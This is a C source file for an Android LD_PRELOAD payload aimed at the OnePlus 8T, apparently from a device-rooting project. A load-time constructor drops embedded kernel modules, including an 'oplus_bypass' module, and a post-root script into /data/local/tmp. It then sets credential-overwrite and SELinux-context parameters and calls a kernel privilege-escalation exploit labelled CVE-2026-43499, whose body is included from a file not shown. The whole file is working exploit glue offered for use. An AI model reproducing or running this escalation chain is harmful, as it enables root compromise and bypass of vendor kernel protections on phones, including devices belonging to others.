/* preload_universal.c — one-file universal preload payload for OnePlus 8T (kebab).
 *
 * LD_PRELOAD this single .so into /system/bin/sh (uid 2000 via adb or
 * Shizuku + AAK launcher). The constructor:
 *   1. unpacks the embedded KernelSU 4.19 LKM, oplus_bypass.ko and the
 *      universal post-root script into /data/local/tmp (no extra files needed)
 *   2. sets the validated 8T exploit defaults + KO/exec parameters
 *   3. runs the proven GhostLock (CVE-2026-43499) escalation chain
 *
 * The post-root script then loads the modules and, using `ksud manager add`,
 * registers every major KernelSU-family manager signature into the KO so a
 * SINGLE compiled KO crowns whichever manager the user actually installed
 * (KernelSU / KernelSU-Next / BakaSU / SukiSU-Nova).
 *
 * Build:
 *   aarch64-linux-android21-clang -shared -fPIC -O2 -pthread \
 *       -o preload_universal.so preload_universal.c
 *
 * NOTE: this source lives in universal_build/src/. It #includes the exploit
 * and target-defines from the main project's POC dir via -I include paths.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>

#include "embedded_assets.h"

#define TMPDIR "/data/local/tmp"

/* The proven exploit: rename its main so we can call it from the constructor. */
#define main gl_pju110_main
#include "pi_attr_419.c"
#undef main

static void write_file(const char *path, const unsigned char *data,
                       unsigned int len, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) return;
    unsigned int off = 0;
    while (off < len) {
        ssize_t w = write(fd, data + off, len - off);
        if (w <= 0) break;
        off += (unsigned int)w;
    }
    close(fd);
    chmod(path, mode);
    sync();
}

static void env_default(const char *k, const char *v)
{
    if (!getenv(k)) setenv(k, v, 1);
}

__attribute__((constructor)) static void universal_ctor(void)
{
    /* Do not propagate LD_PRELOAD into the children we fork/exec. */
    unsetenv("LD_PRELOAD");

    /* 1) unpack embedded assets (paths mirror the release layout). */
    write_file(TMPDIR "/kernelsu-8t-v3.0.0.ko", ksu_ko, ksu_ko_len, 0644);
    write_file(TMPDIR "/oplus_bypass.ko", bypass_ko, bypass_ko_len, 0644);
    write_file(TMPDIR "/post_root_universal.sh", postroot, postroot_len, 0755);

    /* 2) validated 8T escalation parameters (identical to release preload.c). */
    env_default("GL_ATTR", "cred");
    env_default("GL_AUTO", "1");
    env_default("GL_PERM", "1");
    env_default("GL_ZEROSIG", "1");
    env_default("GL_IDENT", "1");
    env_default("GL_RCRED", "1");
    env_default("GL_RETRY", "3");

    /* 3) KO late-load + universal post-root script. */
    env_default("GL_KO", TMPDIR "/kernelsu-8t-v3.0.0.ko");
    env_default("GL_EXEC",
                "sh " TMPDIR "/post_root_universal.sh > " TMPDIR "/postroot.log 2>&1");
    env_default("GL_SETCON", "u:r:ksu:s0");

    /* 4) run the escalation chain (never returns: parent holds the waiter). */
    gl_pju110_main();
}
